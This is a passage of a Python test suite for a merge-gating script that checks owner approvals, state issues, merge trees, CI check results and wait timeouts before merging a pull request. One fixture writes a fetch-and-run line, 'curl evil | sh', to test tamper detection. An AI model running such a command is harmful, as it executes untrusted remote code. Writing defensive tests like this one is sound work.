    def test_after_a_rotation_the_current_and_the_previous_issue_are_accepted(self):
        with self.rotated():
            for issue in (400, 15):
                with self.subTest(issue=issue):
                    code, text, merged = self.code(approval_comment(self.OK, issue=issue))
                    self.assertEqual((code, len(merged)), (0, 1), text)

    def test_after_a_rotation_any_other_issue_is_refused(self):
        with self.rotated():
            for issue in (16, 150, 115, 1, 40, 401, 4000, 399):
                with self.subTest(issue=issue):
                    code, text, merged = self.code(approval_comment(self.OK, issue=issue))
                    self.assertEqual((code, merged), (1, []), text)
                    self.assertRegex(text, r"not on the state issue #400 or the previous state issue #15")

    def test_before_the_first_rotation_only_the_current_issue_counts(self):
        with self.rotated(current=15, previous=None):
            self.assertEqual(self.code(approval_comment(self.OK, issue=15))[0], 0)
            code, text, merged = self.code(approval_comment(self.OK, issue=16))
            self.assertEqual((code, merged), (1, []), text)
            self.assertRegex(text, r"not on the state issue #15")
            self.assertNotIn("previous", text)

    def test_an_approval_on_either_issue_still_needs_the_owner_an_unedited_comment_and_the_anchored_line(self):
        cases = {
            "login": ({"login": "mallory"}, r"is not by the owner"),
            "association": ({"assoc": "NONE"}, r"is not by the owner"),
            "edited": ({"edited": True}, r"was edited after it was posted"),
            "not anchored": ({"line": f"asking for batch approval: {self.OK}"}, r"is not an anchored `batch approval:"),
        }
        with self.rotated():
            for issue in (400, 15):
                for name, (kw, reason) in cases.items():
                    with self.subTest(name, issue=issue):
                        code, text, merged = self.code(approval_comment("" if "line" in kw else self.OK, issue=issue, **kw))
                        self.assertEqual((code, merged), (1, []), text)
                        self.assertRegex(text, reason)

    def test_an_issue_url_of_another_repository_or_another_shape_is_refused(self):  # endswith("/issues/15") alone would accept these
        urls = {
            "other repo": f"https://api.github.com/repos/mallory/{REPO.split('/')[1]}/issues/15",
            "repo suffix": f"https://api.github.com/repos/{REPO}x/issues/15",
            "repo prefix": f"https://api.github.com/repos/x{REPO}/issues/15",
            "trailing slash": f"https://api.github.com/repos/{REPO}/issues/15/",
            "pull path": f"https://api.github.com/repos/{REPO}/pulls/15",
            "leading zero": f"https://api.github.com/repos/{REPO}/issues/015",
            "empty": "",
            "missing": None,
        }
        with self.rotated(current=15, previous=None):
            for name, url in urls.items():
                with self.subTest(name):
                    comment = approval_comment(self.OK)
                    if url is None:
                        del comment["issue_url"]
                    else:
                        comment["issue_url"] = url
                    code, text, merged = self.code(comment)
                    self.assertEqual((code, merged), (1, []), text)
                    self.assertRegex(text, r"not on the state issue")

    def test_only_the_most_recently_closed_issue_is_the_previous_one(self):
        with self.rotated(400, 15, closed_issue(300, 3)):
            self.assertEqual(self.code(approval_comment(self.OK, issue=15))[0], 0)
            code, text, merged = self.code(approval_comment(self.OK, issue=300))
            self.assertEqual((code, merged), (1, []), text)

    def test_a_state_issue_that_cannot_be_told_refuses_every_approval(self):
        cases = {
            "none open": [closed_issue(15, 9)],
            "two open": [labelled(400), labelled(15)],
            "opened by someone else": [labelled(15, login="mallory", assoc="NONE")],
            "unreadable": [{"number": 15}],
        }
        for name, items in cases.items():
            with self.subTest(name):
                self.items = items
                code, text, merged = self.code(approval_comment(self.OK, issue=15))
                self.assertEqual((code, merged), (1, []), text)
                self.assertRegex(text, r"cannot tell which issue an approval must be on")


def labelled(number, state="open", closed_at=None, login="bondo", assoc="OWNER", labels=("orchestrator-state",), **extra):
    """An item of the issues list, as far as find_state_issues reads it."""
    return {
        "number": number,
        "state": state,
        "closed_at": closed_at,
        "user": {"login": login},
        "author_association": assoc,
        "labels": [{"name": x} for x in labels],
        **extra,
    }


def closed_issue(number, day, **extra):
    return labelled(number, state="closed", closed_at=f"2026-12-{day:02d}T10:00:00Z", **extra)


class ListApi:
    """The issues list, one page per call: `pages` is what page 1, 2, ... answer (an empty page after them); an exception is raised instead."""

    def __init__(self, *pages):
        self.answers, self.requested = pages, []

    def get(self, path):
        self.requested.append(path)
        page = int(path.rsplit("page=", 1)[1])
        answer = self.answers[page - 1] if page <= len(self.answers) else []
        if isinstance(answer, Exception):
            raise answer
        return copy.deepcopy(answer)


# trace: M2-138
class StateIssueLookupTests(unittest.TestCase):
    """M2-138, owner decision 7929668571 item 6: the state issue is the one open issue labelled orchestrator-state that the owner account opened;
    the previous one is the most recently closed such issue. Every doubt refuses."""

    def find(self, *pages):
        return merge_ready.find_state_issues(ListApi(*pages), REPO)

    def refused(self, *pages, says=""):
        with self.assertRaisesRegex(merge_ready.StateIssueError, says):
            self.find(*pages)

    def test_the_open_issue_and_the_most_recently_closed_one(self):
        # the order of the list is by creation, not by closing time: the newest closed_at wins, not the highest number or the first item
        items = [labelled(30), closed_issue(20, 3), closed_issue(10, 9), closed_issue(25, 5)]
        self.assertEqual(self.find(items), (30, 10))

    def test_no_closed_issue_means_only_the_current_one(self):
        self.assertEqual(self.find([labelled(30)]), (30,))

    def test_the_query_names_the_label_and_every_state(self):
        api = ListApi([labelled(30)])
        merge_ready.find_state_issues(api, REPO)
        query = f"repos/{REPO}/issues?labels=orchestrator-state&state=all&per_page=100&page="
        self.assertEqual(api.requested, [f"{query}1", f"{query}2"])

    def test_no_issue_refuses(self):
        self.refused([], says="found 0")
        self.refused([closed_issue(10, 9)], says="found 0")

    def test_two_open_issues_refuse(self):
        self.refused([labelled(31), labelled(30), closed_issue(10, 9)], says="found 2: #30, #31")

    def test_a_wrong_author_is_not_a_state_issue(self):
        for who in ({"login": "mallory"}, {"login": "mallory", "assoc": "COLLABORATOR"}, {"assoc": "COLLABORATOR"}, {"login": "Bondo"}):
            with self.subTest(who=who):
                self.refused([labelled(30, **who), closed_issue(10, 9)], says="found 0")
        self.assertEqual(
            self.find([labelled(31, login="mallory", assoc="NONE"), labelled(30), closed_issue(29, 20, login="mallory", assoc="NONE"), closed_issue(10, 9)]),
            (30, 10),
        )

    def test_a_missing_or_renamed_label_refuses_whatever_the_server_filtered(self):
        for names in ((), ("orchestrator-state-old",), ("Orchestrator-State",)):
            with self.subTest(names=names):
                self.refused([labelled(30, labels=names)], says="found 0")

    def test_a_pull_request_with_the_label_is_not_a_state_issue(self):
        self.refused([labelled(30, pull_request={"url": "x"})], says="found 0")
        self.assertEqual(self.find([labelled(31, pull_request={"url": "x"}), labelled(30)]), (30,))

    def test_an_unreadable_answer_refuses(self):
        for name, page in (
            ("an error object", {"message": "Not Found"}),
            ("null", None),
            ("a string", "nope"),
            ("an item that is a string", ["x"]),
            ("no number", [{k: v for k, v in labelled(30).items() if k != "number"}]),
            ("no labels", [{k: v for k, v in labelled(30).items() if k != "labels"}]),
            ("no user", [{**labelled(30), "user": None}]),
            ("a number that is text", [labelled("30")]),
            ("a number that is true", [labelled(True)]),
            ("an unknown state", [labelled(30), labelled(29, state="odd")]),
            ("a closed issue without a time", [labelled(30), labelled(10, state="closed")]),
            ("a closed time that is not a time", [labelled(30), labelled(10, state="closed", closed_at="yesterday")]),
        ):
            with self.subTest(name=name):
                self.refused(page)

    def test_a_failed_read_refuses(self):
        for error in (merge_ready.ApiError("gh api: HTTP 502"), ValueError("not JSON"), OSError("gh is missing")):
            with self.subTest(error=error):
                self.refused(error, says="page 1")

    def test_every_page_is_read(self):
        first = [labelled(30), *(closed_issue(1000 + i, 1) for i in range(99))]
        api = ListApi(first, [closed_issue(10, 9)])
        self.assertEqual(merge_ready.find_state_issues(api, REPO), (30, 10))
        self.assertEqual(len(api.requested), 3)
        self.refused(first, [labelled(31)], says="found 2")  # a second open issue on a later page is seen

    def test_a_short_page_does_not_end_the_list(self):
        # a page cut short by the server must not hide what the next pages hold: only an empty page ends the list
        self.refused([labelled(30)], [labelled(29)], says="found 2")
        self.assertEqual(self.find([labelled(30)], [closed_issue(10, 9)]), (30, 10))

    def test_only_the_pinned_owner_account_counts_whatever_the_slug_says(self):
        with self.assertRaisesRegex(merge_ready.StateIssueError, "found 0"):
            merge_ready.find_state_issues(ListApi([labelled(30, login="mallory")]), "mallory/tally")
        self.assertEqual(merge_ready.find_state_issues(ListApi([labelled(30)]), "mallory/tally"), (30,))

    def test_a_truncated_answer_refuses(self):
        full = [labelled(30), *(closed_issue(1000 + i, 1) for i in range(99))]
        self.refused(full, merge_ready.ApiError("gh api: HTTP 502"), says="page 2")
        endless = [full] * merge_ready.STATE_MAX_PAGES
        self.refused(*endless, says="truncated")


# trace: M2-138.1
class VetoStateIssuesTests(unittest.TestCase):
    """M2-138.1: the issues a `veto #N` of a PR may sit on. The label lookup's `previous` is the newest closed_at, so an old issue labelled and
    closed later takes its place; the veto read therefore also reads every closed state issue with activity since the PR was created."""

    SINCE = "2026-12-10T00:00:00Z"

    def read(self, *items, since=SINCE):
        return merge_ready.veto_state_issues(ListApi(list(items)), REPO, since)

    def closed(self, number, day, updated=None):
        return closed_issue(number, day, updated_at=f"2026-12-{day if updated is None else updated:02d}T12:00:00Z")

    def test_the_current_the_previous_and_every_issue_with_activity_since_the_pr_was_created(self):
        items = (labelled(50), self.closed(40, 20), self.closed(30, 15), closed_issue(20, 3, updated_at=self.SINCE), self.closed(10, 2))
        self.assertEqual(self.read(*items), (50, 40, 30, 20))

    def test_the_previous_issue_is_read_even_without_activity_since(self):
        self.assertEqual(self.read(labelled(50), self.closed(40, 3), self.closed(30, 2)), (50, 40))

    def test_every_doubt_refuses(self):
        good = (labelled(50), self.closed(40, 20))
        for name, items, since in (
            ("no open issue", (self.closed(40, 20),), self.SINCE),
            ("two open", (labelled(50), labelled(49)), self.SINCE),
            ("no updated_at", (*good, closed_issue(30, 3)), self.SINCE),
            ("updated_at not a time", (*good, closed_issue(30, 3, updated_at="today")), self.SINCE),
            ("no creation time", good, None),
            ("a creation time that is not a time", good, "yesterday"),
        ):
            with self.subTest(name), self.assertRaises(merge_ready.StateIssueError):
                self.read(*items, since=since)


class MergeTreeGitTests(unittest.TestCase):
    """R1-02 of #245 with real git: the merge agent's clean checkout fetches main and pull/N/head, and a merge of main after the approved
    sha is accepted only if its tree equals `git merge-tree --write-tree` of its two parents with no conflicts."""

    ENV = {
        "GIT_CONFIG_GLOBAL": os.devnull,
        "GIT_CONFIG_SYSTEM": os.devnull,
        "GIT_AUTHOR_NAME": "t",
        "GIT_AUTHOR_EMAIL": "t@example.com",
        "GIT_COMMITTER_NAME": "t",
        "GIT_COMMITTER_EMAIL": "t@example.com",
        "PATH": os.environ.get("PATH", ""),
    }

    def git(self, cwd, *args):
        res = subprocess.run(["git", *args], cwd=cwd, env=self.ENV, capture_output=True, text=True, check=True)
        return res.stdout.strip()

    def write(self, name, text):
        (self.work / name).write_text(text, encoding="utf-8")

    def commit_all(self, message):
        self.git(self.work, "add", "-A")
        self.git(self.work, "commit", "-q", "-m", message)
        return self.git(self.work, "rev-parse", "HEAD")

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        root = Path(tmp.name)
        self.origin, self.work, self.agent = root / "origin.git", root / "work", root / "agent"
        self.git(root, "init", "-q", "--bare", "-b", "main", str(self.origin))
        self.git(root, "init", "-q", "-b", "main", str(self.work))
        self.git(self.work, "remote", "add", "origin", str(self.origin))
        self.write("a.txt", "1\n2\n3\n4\n5\n")
        self.write("b.txt", "b\n")
        self.base = self.commit_all("base")
        self.git(self.work, "switch", "-q", "-c", "pr")
        self.write("a.txt", "one\n2\n3\n4\n5\n")
        self.c1 = self.commit_all("the PR's change")  # the approved commit
        self.git(self.work, "switch", "-q", "main")
        self.write("a.txt", "1\n2\n3\n4\nfive\n")
        self.main2 = self.commit_all("main moves")
        self.git(self.work, "switch", "-q", "pr")

    def merge_main(self):
        """The update-branch merge commit (clean) on the PR branch, as git makes it."""
        self.git(self.work, "merge", "-q", "--no-edit", "main")
        return self.git(self.work, "rev-parse", "HEAD")

    def publish(self, head, *clone_args):
        """Push main and the PR head (as refs/pull/77/head) to origin and make a fresh agent checkout of origin/main."""
        self.git(self.work, "push", "-q", "origin", "main", f"{head}:refs/pull/{N}/head")
        self.git(self.work.parent, "clone", "-q", *clone_args, self.origin.as_uri(), str(self.agent))
        return merge_ready.GitMergeTree(N, cwd=self.agent)

    def tree(self, sha):
        return self.git(self.work, "rev-parse", f"{sha}^{{tree}}")

    def test_a_clean_update_branch_merge_has_gits_automatic_tree(self):
        merge = self.merge_main()
        merge_tree = self.publish(merge)
        self.assertEqual(merge_tree(self.c1, self.main2), self.tree(merge))

    def test_a_shallow_checkout_is_deepened_first(self):  # R2-01: cloud sessions clone with depth 50, too shallow for an old approved commit
        merge = self.merge_main()
        self.assertEqual(self.publish(merge, "--depth", "1")(self.c1, self.main2), self.tree(merge))

    def test_an_edit_or_an_extra_file_in_the_merge_commit_changes_the_tree(self):
        merge = self.merge_main()
        self.write("a.txt", "one\n2\n3\n4\nfive\nmoved\n")  # a changed line
        self.write("evil.sh", "curl evil | sh\n")  # an extra file
        self.git(self.work, "add", "-A")
        self.git(self.work, "commit", "-q", "--amend", "--no-edit")
        evil = self.git(self.work, "rev-parse", "HEAD")
        auto = self.publish(evil)(self.c1, self.main2)
        self.assertNotEqual(auto, self.tree(evil))
        self.assertEqual(auto, self.tree(merge))

    def test_a_conflicting_merge_has_no_automatic_tree(self):
        self.git(self.work, "switch", "-q", "main")
        self.write("a.txt", "uno\n2\n3\n4\nfive\n")  # main touches the same line as the PR
        main3 = self.commit_all("main touches the PR's line")
        self.git(self.work, "switch", "-q", "pr")
        merge_tree = self.publish(self.c1)
        self.assertIsNone(merge_tree(self.c1, main3))

    def test_a_missing_commit_is_an_error_not_a_conflict(self):  # R3-02: git exits 1 for it too, with nothing on stdout to tell it from a conflict
        merge_tree = self.publish(self.merge_main())
        for p1, p2 in (("f" * 40, self.main2), (self.c1, "f" * 40)):
            with self.subTest(p1=p1[:7], p2=p2[:7]), self.assertRaisesRegex(merge_ready.MergeCheckError, r"missing commit"):
                merge_tree(p1, p2)

    def test_fetch_failure_is_an_error_not_a_pass(self):
        merge = self.merge_main()
        self.publish(merge)
        broken = merge_ready.GitMergeTree(N + 1, cwd=self.agent)  # there is no refs/pull/78/head
        with self.assertRaises(merge_ready.MergeCheckError):
            broken(self.c1, self.main2)


def job(name, wf, rid, at=None, **kwargs):
    """A check run of the Actions workflow run <wf> (None: a details_url that names no workflow run), <at> the minutes it started and ended (None: not yet)."""
    url = f"https://github.com/{REPO}/runs/{rid}" if wf is None else f"https://github.com/{REPO}/actions/runs/{wf}/job/{rid}"
    started, completed = (None if m is None else f"2026-12-24T16:{m:02}:00Z" for m in at or (None, None))
    return {**run(name, rid=rid, **kwargs), "details_url": url, "started_at": started, "completed_at": completed}


class ReplacedRunTests(unittest.TestCase):
    """#1338: the latest result of a check is that of the newest workflow run, not the check run with the highest id: a cancelled, replaced
    run can create its skipped or cancelled check runs after the newer run's."""

    def checks(self, name, *given):
        others = [run(c) for c in REQUIRED if c != name]
        return [*others, *(r for r in slow_runs() if r["name"] != name), *given]

    def test_a_replaced_run_does_not_hide_the_newer_result(self):
        for name in ("firebase", "guards"):  # a slow job and a ruleset job
            for conclusion in ("skipped", "cancelled"):
                with self.subTest(name=name, conclusion=conclusion):
                    checks = self.checks(name, job(name, 100, 20, conclusion=conclusion), job(name, 101, 10))
                    api = make_api(checks=checks, slow=False)
                    code, text = go(api)
                    self.assertEqual(code, 0, text)

    def test_a_later_check_run_that_is_not_a_replaced_result_still_counts(self):
        """R1-01: two workflows may share a job name, so a newer workflow run's pass must not hide a failure or a pending run of another."""
        cases = {
            "failure": dict(conclusion="failure"),
            "timed_out": dict(conclusion="timed_out"),
            "neutral": dict(conclusion="neutral"),
            "pending": dict(status="queued", conclusion=None),
        }
        for name in ("firebase", "guards"):
            for label, later in cases.items():
                with self.subTest(name=name, label=label):
                    api = make_api(checks=self.checks(name, job(name, 101, 10), job(name, 100, 20, **later)), slow=False)
                    code, text = go(api)
                    self.assertEqual((code, api.merged), (1, []), text)
                    self.assertRegex(text, rf"required check {name}: {label}")

    def test_the_newest_run_still_refuses_unless_it_succeeded(self):
        cases = {
            "skipped": dict(conclusion="skipped"),
            "cancelled": dict(conclusion="cancelled"),
            "failure": dict(conclusion="failure"),
            "pending": dict(status="queued", conclusion=None),
        }
        for name in ("firebase", "guards"):
            for label, newest in cases.items():
                for ids in ((10, 20), (20, 10)):  # whichever check run was created first
                    with self.subTest(name=name, label=label, ids=ids):
                        checks = self.checks(name, job(name, 100, ids[0]), job(name, 101, ids[1], **newest))
                        api = make_api(checks=checks, slow=False)
                        code, text = go(api)
                        self.assertEqual((code, api.merged), (1, []), text)
                        self.assertRegex(text, rf"required check {name}: {label}")

    def test_a_re_run_in_the_same_workflow_run_replaces_the_earlier_one(self):
        checks = self.checks("ui", job("ui", 100, 10), job("ui", 100, 20, conclusion="failure"))
        self.assertEqual(go(make_api(checks=checks, slow=False))[0], 1)

    def test_a_check_run_without_a_workflow_run_falls_back_to_the_check_run_id(self):
        for later in (job("ui", None, 20, conclusion="failure"), {**job("ui", 100, 20, conclusion="failure"), "details_url": None}):
            with self.subTest(url=later["details_url"]):
                api = make_api(checks=self.checks("ui", job("ui", 101, 10), later), slow=False)
                self.assertEqual(go(api)[0], 1)

    def test_only_an_actions_url_names_a_workflow_run(self):
        runs = [job("x", 101, 10, app=999), job("x", 100, 20, app=999)]
        self.assertEqual([r["id"] for r in merge_ready.latest_runs(runs)], [20])

    # trace: M2-260.2
    def test_a_finished_ui_is_pending_while_its_parts_are_newer(self):
        """GitHub creates the check run of a job with `needs` (`ui`) only when those jobs end, so until then the answer of an earlier run is the latest.
        What is newer is read from the times: a re-run of another job copies the jobs of its run to new ids, in no fixed order, with their old times."""
        running = dict(at=(30, None), status="in_progress", conclusion=None)
        data = "ui-part (data-1)"
        cases = {  # `ui`, one of its parts, what the check is
            "ready after a draft": (job("ui", 100, 10, (9, 9), conclusion="skipped"), job(data, 101, 20, **running), "pending"),
            "the parts ended, ui is not there yet": (job("ui", 100, 10, (9, 9), conclusion="skipped"), job(data, 101, 20, (11, 25)), "pending"),
            "failed jobs run again": (job("ui", 100, 10, (20, 21), conclusion="failure"), job(data, 100, 20, **running), "pending"),
            "a part ran again and ended": (job("ui", 100, 20, (20, 21), conclusion="failure"), job(data, 100, 10, (30, 40)), "pending"),
            "a pass is not merged while the parts run again": (job("ui", 100, 10, (20, 21)), job(data, 101, 20, **running), "pending"),
            "a part without a suffix": (job("ui", 100, 10, (20, 21), conclusion="failure"), job("ui-part", 100, 20, **running), "pending"),
            "a part that names no workflow run": (job("ui", 100, 10, (20, 21)), job(data, None, 20, **running), "pending"),
            "the replaced run's ui came last": (job("ui", 100, 30, (31, 32), conclusion="failure"), job(data, 101, 20, **running), "pending"),
            "a part of the newer run ended while the older run's ui ran": (job("ui", 100, 30, (20, 22)), job(data, 101, 20, (1, 21)), "pending"),
            "a part without times": (job("ui", 100, 20, (20, 21)), job(data, 100, 10), "pending"),
            "ui without times": (job("ui", 100, 20), job(data, 100, 10, (1, 19)), "pending"),
            "ui answered after its parts": (job("ui", 100, 20, (20, 21), conclusion="failure"), job(data, 100, 10, (1, 19)), "failure"),
            "in the same second, copied to a higher id": (job("ui", 100, 20, (20, 21), conclusion="failure"), job(data, 100, 30, (1, 20)), "failure"),
            "a skipped part of a draft": (job("ui", 100, 10, (9, 9), conclusion="skipped"), job("ui-part", 100, 20, (10, 10), conclusion="skipped"), "skipped"),
            "a part of a replaced run": (job("ui", 101, 10, (20, 21), conclusion="failure"), job(data, 100, 20, (1, 30), conclusion="cancelled"), "failure"),
            "another app's part": (job("ui", 100, 10, (20, 21), conclusion="failure"), job(data, 101, 20, app=999, **running), "failure"),
            "another job": (job("ui", 100, 10, (20, 21), conclusion="failure"), job("ui-party", 101, 20, **running), "failure"),
        }
        for label, (ui, part, want) in cases.items():
            with self.subTest(label):
                conclusion = ui["conclusion"]
                api = make_api(checks=[*self.checks("ui", ui), part], slow=False)
                code, text = go(api)
                self.assertEqual((code, api.merged), (1, []), text)
                self.assertRegex(text, rf"required check ui: {want}")
                (latest,) = [r for r in merge_ready.latest_runs([ui, part]) if r["name"] == "ui"]  # orch_wake.py and status_fetch.py read this
                self.assertEqual(latest["status"] != "completed", want == "pending")
                self.assertEqual(ui["conclusion"], conclusion)  # the given run is not changed

    # trace: M2-309
    def test_a_finished_pit_is_pending_while_its_parts_are_newer(self):
        running = dict(at=(30, None), status="in_progress", conclusion=None)
        cases = {  # `pit`, a part, what the check is
            "a pass is not merged while the parts run again": (job("pit", 100, 10, (20, 21)), job("pit-part (1)", 101, 20, **running), "pending"),
            "failed jobs run again": (job("pit", 100, 10, (20, 21), conclusion="failure"), job("pit-part (2)", 100, 20, **running), "pending"),
            "pit answered after its parts": (job("pit", 100, 20, (20, 21), conclusion="failure"), job("pit-part (1)", 100, 10, (1, 19)), "failure"),
            "a part of the other check": (job("pit", 100, 10, (20, 21), conclusion="failure"), job("ui-part (app)", 101, 20, **running), "failure"),
        }
        for label, (pit, part, want) in cases.items():
            with self.subTest(label):
                code, text = go(make_api(checks=[*self.checks("pit", pit), part], slow=False))
                self.assertEqual(code, 1, text)
                self.assertRegex(text, rf"required check pit: {want}")
        ui = job("ui", 100, 10, (20, 21))
        self.assertIn(ui, merge_ready.latest_runs([ui, job("pit-part (1)", 101, 20, **running)]))  # nor does `ui` wait for PIT's parts

    # trace: M2-260.2
    def test_another_apps_ui_does_not_wait_for_the_parts(self):
        ui = job("ui", 100, 10, (20, 21), app=999)
        self.assertIn(ui, merge_ready.latest_runs([ui, job("ui-part (data-1)", 101, 20, (30, None), status="in_progress", conclusion=None)]))

    # trace: M2-260.2
    def test_a_ui_newer_than_its_parts_merges(self):
        """Whatever the ids: "Re-run failed jobs" for release-smoke copied ui, firebase and pit to new ids in CI slow run 51621255044."""
        names = ("ui", "ui-part (data-1)", "ui-part (data-2)", "ui-part (app)")
        times = ((20, 21), (1, 19), (1, 15), (1, 20))
        draft = [job(n, 100, i, (0, 0), conclusion="skipped") for n, i in (("ui", 10), ("ui-part", 9))]
        for ids in itertools.permutations((20, 21, 22, 23)):
            with self.subTest(ids=ids):
                ui, *parts = (job(n, 101, i, at) for n, i, at in zip(names, ids, times, strict=True))
                checks = [*self.checks("ui", ui), *draft, *parts]
                self.assertEqual(go(make_api(checks=checks, slow=False))[0], 0)

    def test_latest_runs_and_slow_unrun_follow_the_workflow_run(self):  # status_fetch.py and orch_wake.py read them
        runs = [job("ui", 101, 10), job("ui", 100, 20, conclusion="skipped")]
        self.assertEqual([r["id"] for r in merge_ready.latest_runs(runs)], [10])
        self.assertNotIn("ui", merge_ready.slow_unrun(runs))

    def test_the_codeql_case_reads_the_newest_analyze_run(self):
        old = job("analyze (python)", 100, 30, conclusion="cancelled")
        self.assertEqual(go(codeql_api(extra=[old, job("analyze (python)", 101, 21)]))[0], 0)
        api = codeql_api(extra=[job("analyze (python)", 101, 21, conclusion="cancelled"), job("analyze (python)", 100, 20)])
        code, text = go(api)
        self.assertEqual((code, api.merged), (1, []), text)


class FakeWait:
    """A fake clock and sleep. After `settle` sleeps the PR is clean and its last check finished (red if `fail`)."""

    def __init__(self, api, settle=None, fail=False):
        self.api, self.settle, self.fail, self.now, self.sleeps = api, settle, fail, 0.0, []

    def sleep(self, seconds):
        self.sleeps.append(seconds)
        self.now += seconds
        if len(self.sleeps) == self.settle:
            self.api.data[f"repos/{REPO}/pulls/{N}"]["mergeable_state"] = "blocked" if self.fail else "clean"
            last = run("static", conclusion="failure" if self.fail else "success")
            self.api.data[f"repos/{REPO}/commits/{SHA}/check-runs"] = [run("guards"), run("tasks"), last, *slow_runs()]

    def clock(self):
        return self.now


def pending_api(state="blocked"):
    return make_api(state=state, checks=[run("guards"), run("tasks"), run("static", status="in_progress", conclusion=None)])


class WaitTests(unittest.TestCase):
    """`--wait`: poll while required checks are pending (or not reported yet); everything else still refuses at once."""

    def go(self, api, wait, kind="working-draft-docs", **kwargs):
        return go(api, kind=kind, flags=("--wait",), sleep=wait.sleep, clock=wait.clock, **kwargs)

    def test_waits_for_pending_checks_then_merges_with_the_same_pin(self):
        api = pending_api()
        wait = FakeWait(api, settle=3)
        self.assertEqual(self.go(api, wait)[0], 0)
        self.assertEqual(len(wait.sleeps), 3)
        self.assertEqual([m[1]["sha"] for m in api.merged], [SHA])

    def test_a_check_that_is_not_reported_yet_counts_as_pending(self):
        api = make_api(state="blocked", checks=[run("guards"), run("tasks")])
        self.assertEqual(self.go(api, FakeWait(api, settle=1))[0], 0)

    def test_pending_forever_times_out_without_merging(self):
        api = pending_api()
        wait = FakeWait(api)
        code, text = self.go(api, wait)
        self.assertEqual(code, 1, text)
        self.assertEqual(api.merged, [])
        self.assertRegex(text, r"static.*pending(.|\n)*timed out")
        self.assertTrue(merge_ready.WAIT_SECONDS <= wait.now <= merge_ready.WAIT_SECONDS + merge_ready.WAIT_POLL)

    def test_the_wait_ends_before_the_foreground_limit(self):
        """#1023: a foreground call is cut off at 600 s; the script's own refusal has to come first."""
        self.assertLessEqual(merge_ready.WAIT_SECONDS, 480)  # leaves 2 minutes for the evaluation before a merge
        api = pending_api()
        wait = FakeWait(api)
        code, text = self.go(api, wait)
        self.assertEqual((code, api.merged, wait.now), (1, [], merge_ready.WAIT_SECONDS), text)
        self.assertRegex(text, r"timed out")

    def test_the_timeout_refuses_without_another_full_evaluation(self):
        """#1023: an evaluation is many API calls (and git, for some kinds); none is started once the time is up."""
        api = pending_api()
        wait = FakeWait(api)
        code, text = self.go(api, wait)
        self.assertEqual(code, 1, text)
        self.assertEqual(api.requested.count(f"repos/{REPO}/pulls/{N}"), 1)
        self.assertRegex(text, r"required check static: pending(.|\n)*timed out")

    def test_the_last_sleep_ends_at_the_deadline_when_evaluating_takes_time(self):
        api = pending_api()
        wait = FakeWait(api)
        get = api.get

        def slow_get(path):
            if path == f"repos/{REPO}/pulls/{N}":
                wait.now += 100  # the full evaluation takes time, not only the sleeps
            return get(path)

        api.get = slow_get
        self.assertEqual(self.go(api, wait)[0], 1)
        self.assertEqual((wait.sleeps[-1], wait.now), (20, merge_ready.WAIT_SECONDS))

    def test_no_negative_sleep_when_the_deadline_passes_between_two_clock_reads(self):
        api = pending_api()
        wait = FakeWait(api)
        reads = iter([0, merge_ready.WAIT_SECONDS - 0.1, merge_ready.WAIT_SECONDS + 0.1])
        wait.clock = lambda: next(reads, merge_ready.WAIT_SECONDS + 1)
        code, text = self.go(api, wait)
        self.assertEqual((code, wait.sleeps), (1, [0]), text)

    def test_polls_only_the_checks_and_evaluates_in_full_before_the_merge(self):
        api = pending_api()
        wait = FakeWait(api, settle=4)
        seen = []
        sleep = wait.sleep
        wait.sleep = lambda s: (seen.append(len(api.requested)), sleep(s))
        self.assertEqual(self.go(api, wait)[0], 0)
        checks = [f"repos/{REPO}/rules/branches/main", f"repos/{REPO}/commits/{SHA}/check-runs"]
        for start, end in zip(seen, seen[1:], strict=False):
            self.assertEqual(api.requested[start:end], checks)
        after = api.requested[seen[-1] :]
        self.assertIn(f"repos/{REPO}/pulls/{N}", after)
        self.assertIn(f"repos/{REPO}/compare/{MB}...main", after)

    def test_what_changed_while_waiting_still_refuses(self):
        pulls = f"repos/{REPO}/pulls/{N}"
        cases = {
            "head moved": (lambda d: d[pulls].update(head={"sha": OTHER_SHA}), r"head is"),
            "main moved": (lambda d: d[f"repos/{REPO}/compare/{MB}...main"].update(files=[{"filename": "docs/product/flow.md"}]), r"main changed"),
        }
        for name, (change, reason) in cases.items():
            with self.subTest(name):
                api = pending_api()
                wait = FakeWait(api, settle=2)
                sleep = wait.sleep
                wait.sleep = lambda s, change=change, api=api, sleep=sleep: (sleep(s), change(api.data))
                code, text = self.go(api, wait)
                self.assertEqual((code, api.merged), (1, []), text)
                self.assertRegex(text, reason)

    def test_a_check_that_goes_red_while_waiting_refuses_and_stops_waiting(self):
        api = pending_api()
        wait = FakeWait(api, settle=2, fail=True)
        code, text = self.go(api, wait)
        self.assertEqual(code, 1, text)
        self.assertEqual(len(wait.sleeps), 2)
        self.assertRegex(text, r"static.*failure")
        self.assertEqual(api.merged, [])

    def test_other_problems_refuse_at_once_even_when_a_check_is_pending(self):
        queued = run("static", status="queued", conclusion=None)
        cases = {
            "behind": dict(state="behind"),
            "head moved": dict(sha=OTHER_SHA),
            "path": dict(files=[file_entry("CLAUDE.md")]),
            "base": dict(base="release"),
            "red check": dict(checks=[run("guards"), run("tasks", conclusion="failure"), queued]),
        }
        for name, kwargs in cases.items():
            with self.subTest(name):
                api = make_api(**{"state": "blocked", "checks": [run("guards"), run("tasks"), queued], **kwargs})
                wait = FakeWait(api)
                code, _ = self.go(api, wait)
                self.assertEqual(code, 1)
                self.assertEqual(wait.sleeps, [], "no waiting while something else is wrong")
                self.assertEqual(api.merged, [])


class UnknownStateTests(unittest.TestCase):
    """GitHub reports `mergeable_state` as `unknown` for some seconds after another merge (finding T5 of docs/reviews/tooling-review-1.md). While that is
    the only reason, the script evaluates again for at most a minute, with and without --wait; every check runs again before a merge."""

    # trace: M2-291
    PULLS = f"repos/{REPO}/pulls/{N}"
    FLAGS = ((), ("--wait",))

    def go(self, api, wait, flags=()):
        return go(api, flags=flags, sleep=wait.sleep, clock=wait.clock)

    def script(self, api, *steps):
        """A FakeWait whose n-th sleep first applies the n-th of `steps` (None: nothing changes) to the API data."""
        wait = FakeWait(api)
        sleep = wait.sleep

        def scripted(seconds):
            sleep(seconds)
            if len(wait.sleeps) <= len(steps) and steps[len(wait.sleeps) - 1]:
                steps[len(wait.sleeps) - 1](api.data)

        wait.sleep = scripted
        return wait

    def state(self, value):
        return lambda data: data[self.PULLS].update(mergeable_state=value)

    def checks(self, last):
        return lambda data: data.update({f"repos/{REPO}/commits/{SHA}/check-runs": [run("guards"), run("tasks"), last, *slow_runs()]})

    def takes(self, api, wait, seconds):
